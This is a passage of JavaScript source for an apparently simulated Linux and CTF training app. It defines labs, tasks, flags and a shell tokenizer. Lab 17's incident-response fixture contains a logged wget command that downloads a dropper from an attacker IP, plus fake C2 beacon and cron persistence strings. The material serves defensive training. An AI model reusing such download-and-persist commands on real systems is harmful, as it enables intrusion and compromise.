        { id: "t1", cmd: "ping -c 2 10.10.10.5", text: "Verify target.lab (10.10.10.5) is reachable.", hint: "Run: ping -c 2 10.10.10.5", check: function (ctx) { return ctx.cmd === "ping" && ctx.out.indexOf("10.10.10.5") >= 0 && ctx.out.indexOf("0% packet loss") >= 0; } },
        { id: "t2", cmd: "nmap -sV 10.10.10.5", text: "Scan open ports & service versions on 10.10.10.5.", hint: "Run: nmap -sV 10.10.10.5", check: function (ctx) { return ctx.cmd === "nmap" && ctx.out.indexOf("80/tcp") >= 0 && ctx.out.indexOf("9001/tcp") >= 0; } },
        { id: "t3", cmd: "dig target.lab TXT", text: "Query DNS TXT records for target.lab to spot the web hint.", hint: "Run: dig target.lab TXT", check: function (ctx) { return (ctx.cmd === "dig" || ctx.cmd === "nslookup") && ctx.out.indexOf("robots.txt") >= 0; } },
        { id: "t4", cmd: "curl http://10.10.10.5/s3cr3t-flag.txt", text: "Check /robots.txt, then curl the disallowed flag file.", hint: "Run: curl http://10.10.10.5/robots.txt  then  curl http://10.10.10.5/s3cr3t-flag.txt", check: function (ctx) { return (ctx.cmd === "curl" || ctx.cmd === "wget") && ctx.out.indexOf("BS{nm4p_cur1_r3c0n_m4st3r}") >= 0; } }
      ]
    },
    {
      id: "lab6",
      short: "LAB 06: HEAD & TAIL",
      title: "Linux 06 — Log Slicing & Line Counts",
      prereq: "Auto-loads server.log",
      xp: 130,
      flag: "BS{h34d_t41l_sl1c3_06}",
      desc: "Inspect huge logs quickly without dumping thousands of lines. Use head, tail, nl, and wc to grab the start, end, numbered lines, and count.",
      setup: function () {
        var r = baseRoot();
        var lines = [
          "LINE 01: [BOOT] BlackStroke logger initialized",
          "LINE 02: [INFO] Listening on 10.10.10.100",
          "LINE 03: [INFO] Health check OK",
          "LINE 04: [INFO] Worker pool=4 ready",
          "LINE 05: [WARN] High latency on node-2",
          "LINE 06: [INFO] Session gc complete",
          "LINE 07: [INFO] Heartbeat ok",
          "LINE 08: [INFO] Snapshot written",
          "LINE 09: [INFO] Cache warmed",
          "LINE 10: [INFO] Rotation idle",
          "LINE 11: [INFO] Backup verified",
          "LINE 12: [FLAG] BS{h34d_t41l_sl1c3_06}"
        ];
        r.children.home.children.agent.children = {
          "server.log": F(lines.join("\n") + "\n")
        };
        return r;
      },
      tasks: [
        { id: "t1", cmd: "head -n 3 server.log", text: "View the first 3 lines of server.log.", hint: "Run: head -n 3 server.log", check: function (ctx) { return ctx.cmd === "head" && ctx.out.indexOf("LINE 01") >= 0; } },
        { id: "t2", cmd: "tail -n 2 server.log", text: "View the last 2 lines of server.log to grab the flag.", hint: "Run: tail -n 2 server.log", check: function (ctx) { return ctx.cmd === "tail" && ctx.out.indexOf("BS{h34d_t41l_sl1c3_06}") >= 0; } },
        { id: "t3", cmd: "nl server.log", text: "Display server.log with line numbers.", hint: "Run: nl server.log", check: function (ctx) { return ctx.cmd === "nl" && ctx.out.indexOf("LINE 12") >= 0; } },
        { id: "t4", cmd: "wc -l server.log", text: "Count the total number of lines in server.log.", hint: "Run: wc -l server.log", check: function (ctx) { return ctx.usedCmds.indexOf("wc") >= 0 && ctx.out.indexOf("12") >= 0; } }
      ]
    },
    {
      id: "lab7",
      short: "LAB 07: REDIRECTS & DIFF",
      title: "Linux 07 — Output Redirects & File Diffs",
      prereq: "Auto-loads v1.conf & v2.conf",
      xp: 140,
      flag: "BS{d1ff_c0nf1g_p4tch_07}",
      desc: "Create files directly from the shell with > and >>, then spot the secret change between two config versions with diff.",
      setup: function () {
        var r = baseRoot();
        r.children.home.children.agent.children = {
          "v1.conf": F("host=10.10.10.5\nport=8080\nmode=dev\nsecret=none\n"),
          "v2.conf": F("host=10.10.10.5\nport=8080\nmode=prod\nsecret=BS{d1ff_c0nf1g_p4tch_07}\n")
        };
        return r;
      },
      tasks: [
        { id: "t1", cmd: "touch notes.txt", text: "Create an empty file called notes.txt.", hint: "Run: touch notes.txt", check: function (ctx) { return Boolean(getNode(ctx.root, "/home/agent/notes.txt", true)); } },
        { id: "t2", cmd: "echo first > notes.txt", text: "Write text into notes.txt using '>' redirect.", hint: "Run: echo first > notes.txt", check: function (ctx) { var n = getNode(ctx.root, "/home/agent/notes.txt", true); return Boolean(n && n.content && n.content.indexOf("first") >= 0); } },
        { id: "t3", cmd: "echo second >> notes.txt", text: "Append a second line to notes.txt using '>>'.", hint: "Run: echo second >> notes.txt", check: function (ctx) { var n = getNode(ctx.root, "/home/agent/notes.txt", true); return Boolean(n && n.content && n.content.indexOf("first") >= 0 && n.content.indexOf("second") >= 0); } },
        { id: "t4", cmd: "diff v1.conf v2.conf", text: "Compare v1.conf and v2.conf to reveal the flag.", hint: "Run: diff v1.conf v2.conf", check: function (ctx) { return ctx.cmd === "diff" && ctx.out.indexOf("BS{d1ff_c0nf1g_p4tch_07}") >= 0; } }
      ]
    },
    {
      id: "lab8",
      short: "LAB 08: CUT, SORT & TR",
      title: "Linux 08 — Column Slicing, Uniq & Transform",
      prereq: "Auto-loads users.csv & shout.txt",
      xp: 160,
      flag: "BS{cut_s0rt_un1q_tr_08}",
      desc: "Slice CSV columns, count duplicate usernames, and normalize text case using tr.",
      setup: function () {
        var r = baseRoot();
        r.children.home.children.agent.children = {
          "users.csv": F("alice,ops\nbob,dev\nalice,ops\ncarol,sec\nbob,dev\nalice,ops\n"),
          "shout.txt": F("bs{cut_s0rt_un1q_tr_08}\n")
        };
        return r;
      },
      tasks: [
        { id: "t1", cmd: "cut -d , -f 1 users.csv", text: "Extract column 1 (usernames) from users.csv.", hint: "Run: cut -d , -f 1 users.csv", check: function (ctx) { return ctx.usedCmds.indexOf("cut") >= 0 && ctx.out.indexOf("alice") >= 0; } },
        { id: "t2", cmd: "cut -d , -f 1 users.csv | sort", text: "Pipe the usernames into sort.", hint: "Run: cut -d , -f 1 users.csv | sort", check: function (ctx) { return ctx.usedCmds.indexOf("sort") >= 0; } },
        { id: "t3", cmd: "cut -d , -f 1 users.csv | sort | uniq -c", text: "Count how many times each username appears.", hint: "Run: cut -d , -f 1 users.csv | sort | uniq -c", check: function (ctx) { return ctx.usedCmds.indexOf("uniq") >= 0; } },
        { id: "t4", cmd: "cat shout.txt | tr a-z A-Z", text: "Convert shout.txt to uppercase with tr.", hint: "Run: cat shout.txt | tr a-z A-Z", check: function (ctx) { return ctx.usedCmds.indexOf("tr") >= 0 && ctx.out.indexOf("BS{") >= 0; } }
      ]
    },
    {
      id: "lab9",
      short: "LAB 09: SED, AWK & STRINGS",
      title: "Linux 09 — Stream Editing & String Hunting",
      prereq: "Auto-loads noisy.dat & report.txt",
      xp: 170,
      flag: "BS{s3d_4wk_str1ngs_09}",
      desc: "Patch text on the fly with sed, pull fields with awk, carve readable ASCII from a noisy blob with strings, and save output with tee.",
      setup: function () {
        var r = baseRoot();
        r.children.home.children.agent.children = {
          "report.txt": F("status=RED target=10.10.10.5 role=guest\n"),
          "noisy.dat": F("\x00\x01\x02##\x00FLAG=BS{s3d_4wk_str1ngs_09}\x00\x03\x04\x05\n")
        };
        return r;
      },
      tasks: [
        { id: "t1", cmd: "sed s/RED/GREEN/ report.txt", text: "Replace RED with GREEN using sed.", hint: "Run: sed s/RED/GREEN/ report.txt", check: function (ctx) { return ctx.usedCmds.indexOf("sed") >= 0 && ctx.out.indexOf("GREEN") >= 0; } },
        { id: "t2", cmd: "awk \"{print $2}\" report.txt", text: "Print the 2nd column (target=10.10.10.5) using awk.", hint: "Run: awk \"{print $2}\" report.txt", check: function (ctx) { return ctx.usedCmds.indexOf("awk") >= 0 && ctx.out.indexOf("10.10.10.5") >= 0; } },
        { id: "t3", cmd: "strings noisy.dat", text: "Pull readable ASCII text from noisy.dat.", hint: "Run: strings noisy.dat", check: function (ctx) { return ctx.cmd === "strings" && ctx.out.indexOf("BS{s3d_4wk_str1ngs_09}") >= 0; } },
        { id: "t4", cmd: "strings noisy.dat | tee flag.txt", text: "Save the extracted output to flag.txt while viewing it using tee.", hint: "Run: strings noisy.dat | tee flag.txt", check: function (ctx) { return ctx.usedCmds.indexOf("tee") >= 0 && Boolean(getNode(ctx.root, "/home/agent/flag.txt", true)); } }
      ]
    },
    {
      id: "lab10",
      short: "LAB 10: TAR & ARCHIVES",
      title: "Linux 10 — Packing & Extracting Tarballs",
      prereq: "Auto-loads loot.txt & mystery.tar",
      xp: 160,
      flag: "BS{t4r_3xtr4ct_pr0_10}",
      desc: "Identify archive files, pack backups with tar -cf, list contents without extracting using tar -tf, and unpack mystery.tar.",
      setup: function () {
        var r = baseRoot();
        var packed = "BSVFS-TAR-v1\n" + JSON.stringify({ "secret_flag.txt": F("EXTRACTED! BS{t4r_3xtr4ct_pr0_10}\n") });
        r.children.home.children.agent.children = {
          "loot.txt": F("Important evidence file.\n"),
          "mystery.tar": F(packed)
        };
        return r;
      },
      tasks: [
        { id: "t1", cmd: "file mystery.tar", text: "Check the file type of mystery.tar.", hint: "Run: file mystery.tar", check: function (ctx) { return ctx.cmd === "file" && ctx.out.indexOf("tar archive") >= 0; } },
        { id: "t2", cmd: "tar -tf mystery.tar", text: "List what is inside mystery.tar without extracting.", hint: "Run: tar -tf mystery.tar", check: function (ctx) { return ctx.cmd === "tar" && ctx.out.indexOf("secret_flag.txt") >= 0; } },
        { id: "t3", cmd: "tar -xf mystery.tar", text: "Extract mystery.tar into /home/agent.", hint: "Run: tar -xf mystery.tar", check: function (ctx) { return Boolean(getNode(ctx.root, "/home/agent/secret_flag.txt", true)); } },
        { id: "t4", cmd: "cat secret_flag.txt", text: "Read the extracted flag file.", hint: "Run: cat secret_flag.txt", check: function (ctx) { return ctx.cmd === "cat" && ctx.out.indexOf("BS{t4r_3xtr4ct_pr0_10}") >= 0; } }
      ]
    },
    {
      id: "lab11",
      short: "LAB 11: HASH & HEX",
      title: "Linux 11 — Hashing, Hex Dumps & ROT13",
      prereq: "Auto-loads payload.txt & cipher.rot",
      xp: 180,
      flag: "BS{h4sh_h3x_r0t13_11}",
      desc: "Verify file integrity offline with MD5 and SHA-256, inspect raw bytes with xxd, and decode a ROT13 flag.",
      setup: function () {
        var r = baseRoot();
        r.children.home.children.agent.children = {
          "payload.txt": F("BlackStroke Integrity Check\n"),
          "cipher.rot": F(rot13("FLAG: BS{h4sh_h3x_r0t13_11}") + "\n")
        };
        return r;
      },
      tasks: [
        { id: "t1", cmd: "md5sum payload.txt", text: "Compute the MD5 digest of payload.txt.", hint: "Run: md5sum payload.txt", check: function (ctx) { return ctx.cmd === "md5sum" && ctx.out.length >= 32; } },
        { id: "t2", cmd: "sha256sum payload.txt", text: "Compute the SHA-256 digest of payload.txt.", hint: "Run: sha256sum payload.txt", check: function (ctx) { return ctx.cmd === "sha256sum" && ctx.out.length >= 64; } },
        { id: "t3", cmd: "xxd payload.txt", text: "Inspect payload.txt in hex + ASCII.", hint: "Run: xxd payload.txt", check: function (ctx) { return ctx.cmd === "xxd" && ctx.out.indexOf("00000000:") >= 0; } },
        { id: "t4", cmd: "rot13 cipher.rot", text: "Decode cipher.rot to reveal the flag.", hint: "Run: rot13 cipher.rot", check: function (ctx) { return ctx.cmd === "rot13" && ctx.out.indexOf("BS{h4sh_h3x_r0t13_11}") >= 0; } }
      ]
    },
    {
      id: "lab12",
      short: "LAB 12: MULTI-DECODE",
      title: "Linux 12 — Reversed & Layered Decoding",
      prereq: "Auto-loads layer1.rev & layer2.b64",
      xp: 190,
      flag: "BS{r3v_b64_ch41n_12}",
      desc: "Classic CTF warm-up: inspect a reversed clue, reverse it back, then decode Base64 to recover the flag.",
      setup: function () {
        var r = baseRoot();
        var revFlag = b64enc("BS{r3v_b64_ch41n_12}").split("").reverse().join("");
        r.children.home.children.agent.children = {
          "layer1.rev": F("46b.2reyal kcehc\n"),
          "layer2.b64": F(revFlag + "\n")
        };
        return r;
      },
      tasks: [
        { id: "t1", cmd: "cat layer1.rev", text: "Read layer1.rev (it looks backwards!).", hint: "Run: cat layer1.rev", check: function (ctx) { return ctx.cmd === "cat" && ctx.out.indexOf("kcehc") >= 0; } },
        { id: "t2", cmd: "rev layer1.rev", text: "Reverse layer1.rev to read the real instruction.", hint: "Run: rev layer1.rev", check: function (ctx) { return ctx.cmd === "rev" && ctx.out.indexOf("layer2.b64") >= 0; } },
        { id: "t3", cmd: "rev layer2.b64", text: "Reverse layer2.b64 back into valid Base64.", hint: "Run: rev layer2.b64", check: function (ctx) { return ctx.usedCmds.indexOf("rev") >= 0 && ctx.raw.indexOf("layer2.b64") >= 0; } },
        { id: "t4", cmd: "rev layer2.b64 | base64 -d", text: "Pipe rev into base64 -d to print the flag.", hint: "Run: rev layer2.b64 | base64 -d", check: function (ctx) { return ctx.usedCmds.indexOf("base64") >= 0 && ctx.out.indexOf("BS{r3v_b64_ch41n_12}") >= 0; } }
      ]
    },
    {
      id: "lab13",
      short: "LAB 13: SYMLINKS & TREE",
      title: "Linux 13 — Links, Stat & Directory Layout",
      prereq: "Auto-loads workspace/",
      xp: 150,
      flag: "BS{syml1nk_tr33_st4t_13}",
      desc: "Map out a directory tree, measure disk usage, inspect metadata with stat, and create a working symbolic link.",
      setup: function () {
        var r = baseRoot();
        r.children.home.children.agent.children = {
          workspace: D({
            keys: D({ "real_flag.txt": F("BS{syml1nk_tr33_st4t_13}\n") }),
            docs: D({ "guide.txt": F("Use tree, du, stat, and ln -s.\n") })
          })
        };
        return r;
      },
      tasks: [
        { id: "t1", cmd: "tree workspace", text: "Visualize the workspace directory tree.", hint: "Run: tree workspace", check: function (ctx) { return ctx.cmd === "tree" && ctx.out.indexOf("real_flag.txt") >= 0; } },
        { id: "t2", cmd: "du workspace", text: "Check disk usage inside workspace.", hint: "Run: du workspace", check: function (ctx) { return ctx.cmd === "du"; } },
        { id: "t3", cmd: "stat workspace/keys/real_flag.txt", text: "Inspect file metadata (size, perms, owner).", hint: "Run: stat workspace/keys/real_flag.txt", check: function (ctx) { return ctx.cmd === "stat" && ctx.out.indexOf("Access:") >= 0; } },
        { id: "t4", cmd: "ln -s workspace/keys/real_flag.txt flag_link", text: "Create a symlink named flag_link pointing to real_flag.txt.", hint: "Run: ln -s workspace/keys/real_flag.txt flag_link", check: function (ctx) { var n = getNode(ctx.root, "/home/agent/flag_link", false); return Boolean(n && n.type === "link"); } }
      ]
    },
    {
      id: "lab14",
      short: "LAB 14: ENV & SHELL",
      title: "Linux 14 — Environment Variables & Aliases",
      prereq: "Clean agent shell",
      xp: 140,
      flag: "BS{3nv_4l14s_wh1ch_14}",
      desc: "Set and read shell environment variables, create a shortcut alias, and check binary paths with which.",
      setup: function () {
        var r = baseRoot();
        r.children.home.children.agent.children = {
          "task.txt": F("1) export LAB_TOKEN=ready\n2) printenv\n3) alias gs=grep\n4) which grep\n")
        };
        return r;
      },
      tasks: [
        { id: "t1", cmd: "export LAB_TOKEN=ready", text: "Export a new environment variable called LAB_TOKEN.", hint: "Run: export LAB_TOKEN=ready", check: function (ctx) { return ctx.cmd === "export" && ctx.raw.indexOf("LAB_TOKEN=") >= 0; } },
        { id: "t2", cmd: "printenv", text: "List active environment variables to confirm FLAG is set.", hint: "Run: printenv", check: function (ctx) { return (ctx.cmd === "printenv" || ctx.cmd === "env") && ctx.out.indexOf("LAB_TOKEN=") >= 0; } },
        { id: "t3", cmd: "alias gs=grep", text: "Create a custom shell alias (e.g. alias gs=grep).", hint: "Run: alias gs=grep", check: function (ctx) { return ctx.cmd === "alias" && ctx.raw.indexOf("=") >= 0; } },
        { id: "t4", cmd: "which grep", text: "Locate where the grep binary lives.", hint: "Run: which grep", check: function (ctx) { return ctx.cmd === "which" && ctx.out.indexOf("/usr/bin/grep") >= 0; } }
      ]
    },
    {
      id: "lab15",
      short: "LAB 15: SYS TRIAGE",
      title: "Linux 15 — First-60-Seconds PrivEsc Triage",
      prereq: "Auto-loads /etc/os-release",
      xp: 160,
      flag: "BS{tr14g3_pr1v3sc_15}",
      desc: "Run the standard first-minute enumeration checklist whenever you land a shell on a Linux target.",
      setup: function () {
        var r = baseRoot();
        r.children.home.children.agent.children = {
          "flag_note.txt": F("Checklist ready. Complete all 4 triage tasks to unlock the flag.\n")
        };
        return r;
      },
      tasks: [
        { id: "t1", cmd: "whoami", text: "Check which user you are running as.", hint: "Run: whoami", check: function (ctx) { return ctx.cmd === "whoami"; } },
        { id: "t2", cmd: "id", text: "Check your UID, GID, and group memberships.", hint: "Run: id", check: function (ctx) { return ctx.cmd === "id" && ctx.out.indexOf("uid=") >= 0; } },
        { id: "t3", cmd: "sudo -l", text: "Check what sudo privileges your user holds.", hint: "Run: sudo -l", check: function (ctx) { return ctx.cmd === "sudo" && ctx.raw.indexOf("-l") >= 0; } },
        { id: "t4", cmd: "uname -a", text: "Print full kernel & OS architecture info.", hint: "Run: uname -a", check: function (ctx) { return ctx.cmd === "uname" && ctx.out.indexOf("Linux") >= 0; } }
      ]
    },
    {
      id: "lab16",
      short: "LAB 16: NC & SSH PIVOT",
      title: "Network 02 — Banners, Sockets & SSH Login",
      prereq: "Lab VLAN 10.10.10.0/24 active",
      xp: 220,
      flag: "BS{nc_b4nn3r_gr4b_9001}",
      desc: "Inspect your local interface & open sockets, grab the live banner off target.lab:9001 with nc, and pivot into dev.target.lab via simulated SSH.",
      setup: function () {
        var r = baseRoot();
        r.children.home.children.agent.children = {
          "targets.txt": F("target.lab (10.10.10.5) -> port 9001\ndev.target.lab (10.10.10.20) -> SSH agent (creds in DNS TXT)\n")
        };
        return r;
      },
      tasks: [
        { id: "t1", cmd: "ip a", text: "Check your local IP interface.", hint: "Run: ip a", check: function (ctx) { return ctx.cmd === "ip" && ctx.out.indexOf("10.10.10.") >= 0; } },
        { id: "t2", cmd: "ss -tulpn", text: "List listening sockets.", hint: "Run: ss -tulpn", check: function (ctx) { return ctx.cmd === "ss" || ctx.cmd === "netstat"; } },
        { id: "t3", cmd: "nc 10.10.10.5 9001", text: "Grab the CTF banner from 10.10.10.5 port 9001.", hint: "Run: nc 10.10.10.5 9001", check: function (ctx) { return (ctx.cmd === "nc" || ctx.cmd === "netcat") && ctx.out.indexOf("BS{nc_b4nn3r_gr4b_9001}") >= 0; } },
        { id: "t4", cmd: "ssh agent@dev.target.lab", text: "Connect to dev.target.lab over simulated SSH (type 'exit' after).", hint: "Run: ssh agent@dev.target.lab", check: function (ctx) { return ctx.cmd === "ssh" && ctx.out.indexOf("dev.target.lab") >= 0; } }
      ]
    },
    {
      id: "lab17",
      short: "LAB 17: SOC IR",
      title: "SOC 01 — SSH Brute-Force & Dropper Triage",
      prereq: "Auto-loads auth.log, ticket & .dropper",
      xp: 240,
      flag: "BS{s0c_brut3_1r_tr14g3_17}",
      desc: "Triage a live Linux breach alert like a SOC analyst: count SSH brute-force attempts, isolate the successful login, carve the C2 beacon from a hidden payload, and hash the dropper as an IOC.",
      setup: function () {
        var r = baseRoot();
        var authLog = [
          "Dec 29 02:14:03 web-01 sshd[4401]: FAILED user=root src=185.220.101.44 port=52881",
          "Dec 29 02:14:05 web-01 sshd[4402]: FAILED user=admin src=185.220.101.44 port=52884",
          "Dec 29 02:14:08 web-01 sshd[4404]: FAILED user=root src=185.220.101.44 port=52890",
          "Dec 29 02:14:11 web-01 sshd[4406]: FAILED user=ubuntu src=185.220.101.44 port=52895",
          "Dec 29 02:14:15 web-01 sshd[4409]: FAILED user=deploy src=185.220.101.44 port=52901",
          "Dec 29 02:14:19 web-01 sshd[4410]: FAILED user=guest src=10.10.10.99 port=41012",
          "Dec 29 02:15:02 web-01 sshd[4412]: ACCEPTED user=deploy src=185.220.101.44 port=52910",
          "Dec 29 02:15:39 web-01 sudo[4428]: EXEC user=deploy cmd=/usr/bin/wget http://185.220.101.44:4444/d -O .dropper",
          "Dec 29 02:15:40 web-01 sudo[4429]: EXEC user=deploy cmd=/bin/chmod +x .dropper",
          "Dec 29 02:15:44 web-01 audit[4431]: ALERT hidden_file=/home/agent/.dropper"
        ].join("\n") + "\n";

        var ticket = [
          "INCIDENT TICKET: INC-2026-0419",
          "HOST: web-01 (10.10.10.5)",
          "SUMMARY: Burst of failed SSH logins followed by sudo activity.",
          "TIP: Run 'ls -la' to spot hidden files before extracting IOCs."
        ].join("\n") + "\n";

        r.children.home.children.agent.children = {
          "alert_ticket.txt": F(ticket),
          "auth.log": F(authLog),
          ".dropper": F("\x00\x01ELF\x00\x02\x00\x00C2=http://185.220.101.44:4444/beacon\x00\x03\x04PERSIST=/etc/cron.d/sysupd\x00\x00\x05\n")
        };
        return r;
      },
      tasks: [
        { id: "t1", cmd: "grep FAILED auth.log | wc -l", text: "Count total FAILED SSH login attempts in auth.log.", hint: "Run: grep FAILED auth.log | wc -l", check: function (ctx) { return ctx.usedCmds.indexOf("grep") >= 0 && ctx.usedCmds.indexOf("wc") >= 0 && ctx.out.indexOf("6") >= 0; } },
        { id: "t2", cmd: "grep ACCEPTED auth.log", text: "Isolate the successful login to identify the breached user and source IP.", hint: "Run: grep ACCEPTED auth.log", check: function (ctx) { return ctx.usedCmds.indexOf("grep") >= 0 && ctx.out.indexOf("ACCEPTED") >= 0 && ctx.out.indexOf("185.220.101.44") >= 0; } },
        { id: "t3", cmd: "strings .dropper", text: "Extract readable C2 and persistence strings from the hidden .dropper file.", hint: "Check hidden files with 'ls -la', then run: strings .dropper", check: function (ctx) { return ctx.usedCmds.indexOf("strings") >= 0 && ctx.out.indexOf("185.220.101.44:4444") >= 0; } },
        { id: "t4", cmd: "sha256sum .dropper", text: "Compute the SHA-256 IOC hash of .dropper for the blocklist.", hint: "Run: sha256sum .dropper", check: function (ctx) { return ctx.cmd === "sha256sum" && ctx.raw.indexOf(".dropper") >= 0 && ctx.out.length >= 64; } }
      ]
    },
    {
      id: "sandbox",
      short: "SANDBOX",
      title: "Free Sandbox — All 65+ Commands & Lab VLAN",
      prereq: "All files + 10.10.10.0/24 hosts pre-loaded",
      xp: 0,
      flag: "",
      desc: "Open playground. Try mkdir -p, tar -czf, sha256sum, pipes (|), redirects (> / >>), sed, awk, nmap -oN scan.txt 10.10.10.5, wget, nc 10.10.10.5 9001, ssh agent@dev.target.lab (pass: blackstroke), or click COMMANDS above.",
      setup: function () {
        var r = baseRoot();
        r.children.home.children.agent.children = {
          "welcome.txt": F("Free Sandbox ready! Type 'commands' for the full command list.\nTargets: 10.10.10.1 | 10.10.10.5 (target.lab) | 10.10.10.20 (dev.target.lab)\n"),
          "sample.log": F(makeAuthLog()),
          "projects": D({})
        };
        return r;
      },
      tasks: []
    }
  ];

  /* ---------- Quote-Aware Shell Tokenizer & Pipeline Splitter ---------- */
  function splitTop(str, delimChar) {
    var out = [], cur = "", q = "", esc = false;
    for (var i = 0; i < str.length; i++) {
      var c = str[i];
      if (esc) { cur += c; esc = false; continue; }
      if (c === "\\" && q !== "'") { cur += c; esc = true; continue; }
      if ((c === "'" || c === '"') && !q) { q = c; cur += c; continue; }
      if (c === q) { q = ""; cur += c; continue; }
      if (!q && c === delimChar) { out.push(cur); cur = ""; continue; }
      cur += c;
    }
    out.push(cur);
    return out;
  }

  function splitStatements(line) {
    var res = [], cur = "", q = "", esc = false;
    for (var i = 0; i < line.length; i++) {
      var c = line[i];
      if (esc) { cur += c; esc = false; continue; }
      if (c === "\\" && q !== "'") { cur += c; esc = true; continue; }
      if ((c === "'" || c === '"') && !q) { q = c; cur += c; continue; }
      if (c === q) { q = ""; cur += c; continue; }
      if (!q && c === ";") { if (cur.trim()) res.push({ raw: cur.trim(), op: ";" }); cur = ""; continue; }
      if (!q && c === "&" && line[i + 1] === "&") { if (cur.trim()) res.push({ raw: cur.trim(), op: "&&" }); cur = ""; i++; continue; }
      cur += c;
    }
    if (cur.trim()) res.push({ raw: cur.trim(), op: "" });
    return res;
  }

  function tokenize(segment, env) {
    var toks = [], cur = "", has = false, quoted = false, q = "", esc = false;
    function push() {
      if (has) { toks.push({ val: cur, quoted: quoted }); cur = ""; has = false; quoted = false; }
    }
    for (var i = 0; i < segment.length; i++) {
      var c = segment[i];
      if (esc) { cur += c; has = true; esc = false; continue; }
      if (c === "\\" && q !== "'") { esc = true; has = true; continue; }
      if ((c === "'" || c === '"') && !q) { q = c; quoted = true; has = true; continue; }
      if (c === q) { q = ""; continue; }
      if (!q && c === "$") {
        var m = segment.slice(i + 1).match(/^([A-Za-z_][A-Za-z0-9_]*|\?)/);
        if (m) { cur += env[m[1]] != null ? env[m[1]] : ""; has = true; i += m[1].length; continue; }
      }
      if (q === '"' && c === "$") {
        var m2 = segment.slice(i + 1).match(/^([A-Za-z_][A-Za-z0-9_]*|\?)/);
        if (m2) { cur += env[m2[1]] != null ? env[m2[1]] : ""; has = true; i += m2[1].length; continue; }
      }
      if (!q && /\s/.test(c)) { push(); continue; }
      if (!q && (c === ">" || c === "<")) {
        if (c === ">" && cur === "2") {
          if (segment[i + 1] === "&" && segment[i + 2] === "1") { toks.push({ val: "2>&1", op: true }); cur = ""; has = false; i += 2; continue; }
          toks.push({ val: "2>", op: true }); cur = ""; has = false; continue;
        }
        push();
        if (c === ">" && segment[i + 1] === ">") { toks.push({ val: ">>", op: true }); i++; }
        else toks.push({ val: c, op: true });
        continue;
      }
      cur += c; has = true;
    }
    push();
    return toks;
  }

  /* ---------- Core UI & Runtime ---------- */
  function init() {
    var rootEl = document.getElementById("bs-labs-root");
    if (!rootEl) return;

    var state = loadState();
    if (!state.flagGateV1) { state.fs = {}; state.flagGateV1 = true; saveState(state); }
    function isLabAllDone(lab) {
      if (!lab || !lab.tasks || !lab.tasks.length) return false;
      var dm = (state.done && state.done[lab.id]) || {};
      return lab.tasks.every(function (t) { return Boolean(dm[t.id]); });
    }
    function maskFlags(txt, lab) {
      if (!txt || !lab || !lab.flag || !lab.tasks || !lab.tasks.length) return txt;
      var dm = (state.done && state.done[lab.id]) || {};
      var cnt = lab.tasks.filter(function (t) { return Boolean(dm[t.id]); }).length;
      var msg = "[FLAG LOCKED - complete " + cnt + "/" + lab.tasks.length + " tasks to unlock]";
      return String(txt).replace(/BS\{[^}\r\n]+\}/gi, msg);
    }
    var currentLab = LABS.find(function (l) { return l.id === state.active; }) || LABS[0];
    var vfs = null;
    var cwd = "/home/agent";
    var prevCwd = "/home/agent";
    var user = "agent";
    var hostName = "blackstroke";
    var remoteMode = null; // null or { host, ip, user, home }
    var env = { USER: "agent", HOME: "/home/agent", PATH: "/usr/local/bin:/usr/bin:/bin", SHELL: "/bin/bash", PWD: "/home/agent", "?": "0" };
    var aliases = { ll: "ls -la", la: "ls -A" };
    var history = [];
    var histIdx = 0;

    function totalMaxXP() {
      var s = 0; LABS.forEach(function (l) { s += l.xp; }); return s;
    }
    function calcXP() {
      var s = 0;
      LABS.forEach(function (l) {
        if (!l.xp) return;
        var d = state.done[l.id] || {};
        var doneCnt = l.tasks.filter(function (t) { return d[t.id]; }).length;
        if (doneCnt === l.tasks.length && l.tasks.length > 0) s += l.xp;
        else s += Math.floor((doneCnt / Math.max(1, l.tasks.length)) * l.xp);
      });
      return s;
    }

    function loadLabFS(lab, forceReset) {
      if (!forceReset && state.fs && state.fs[lab.id]) {
        vfs = clone(state.fs[lab.id]);
      } else {
        vfs = lab.setup();
        if (!state.fs) state.fs = {};
        state.fs[lab.id] = clone(vfs);
        saveState(state);
      }
      cwd = "/home/agent"; prevCwd = "/home/agent"; user = "agent"; hostName = "blackstroke"; remoteMode = null;
      env.PWD = cwd; env.USER = user; env.HOME = "/home/agent";
    }
    function persistFS() {
      if (!state.fs) state.fs = {};
      state.fs[currentLab.id] = clone(vfs);
      saveState(state);
    }

    /* Build UI */
    rootEl.innerHTML =
      '<div class="bs-labs-top">' +
        '<div class="bs-labs-brandline">' +
          '<span class="bs-labs-title">BLACK<b>STROKE</b> // INTERACTIVE LINUX LABS</span>' +
          '<span class="bs-labs-badge prereq" id="bs-lab-prereq">PREREQ: NONE</span>' +
          '<span class="bs-labs-badge xp" id="bs-lab-xp">LAB XP: 0 / ' + totalMaxXP() + '</span>' +
        '</div>' +
        '<div class="bs-term-quick">' +
          '<button type="button" class="bs-labs-btn" id="bs-lab-cmdlist">COMMANDS (65+)</button>' +
          '<button type="button" class="bs-labs-btn primary" id="bs-lab-reset">RESET LAB</button>' +
        '</div>' +
      '</div>' +
      '<div class="bs-labs-rooms" id="bs-lab-rooms"></div>' +
      '<div class="bs-labs-grid">' +
        '<div class="bs-labs-panel">' +
          '<span class="bs-labs-sec-lbl" id="bs-lab-head">MISSION BRIEF</span>' +
          '<p class="bs-labs-desc" id="bs-lab-desc"></p>' +
          '<div class="bs-labs-pbar"><div class="bs-labs-pfill" id="bs-lab-pfill"></div></div>' +
          '<span class="bs-labs-sec-lbl" id="bs-lab-prog">PROGRESS: 0 / 4</span>' +
          '<div class="bs-task-list" id="bs-task-list"></div>' +
          '<div class="bs-flag-box" id="bs-flag-box">' +
            '<span class="bs-labs-sec-lbl">SUBMIT FLAG</span>' +
            '<div class="bs-flag-row">' +
              '<input type="text" class="bs-flag-in" id="bs-flag-in" placeholder="BS{...}" />' +
              '<button type="button" class="bs-labs-btn primary" id="bs-flag-sub">VERIFY</button>' +
            '</div>' +
            '<div class="bs-flag-msg" id="bs-flag-msg"></div>' +
          '</div>' +
        '</div>' +
        '<div class="bs-term-shell">' +
          '<div class="bs-term-bar">' +
            '<span id="bs-term-title">agent@blackstroke — VFS + Lab VLAN (10.10.10.0/24)</span>' +
            '<div class="bs-term-quick">' +
              '<button type="button" class="bs-labs-btn mini" data-qcmd="ls -la">ls -la</button>' +
              '<button type="button" class="bs-labs-btn mini" data-qcmd="commands">commands</button>' +
              '<button type="button" class="bs-labs-btn mini" data-qcmd="clear">clear</button>' +
              '<button type="button" class="bs-labs-btn mini" data-qcmd="help">help</button>' +
            '</div>' +
          '</div>' +
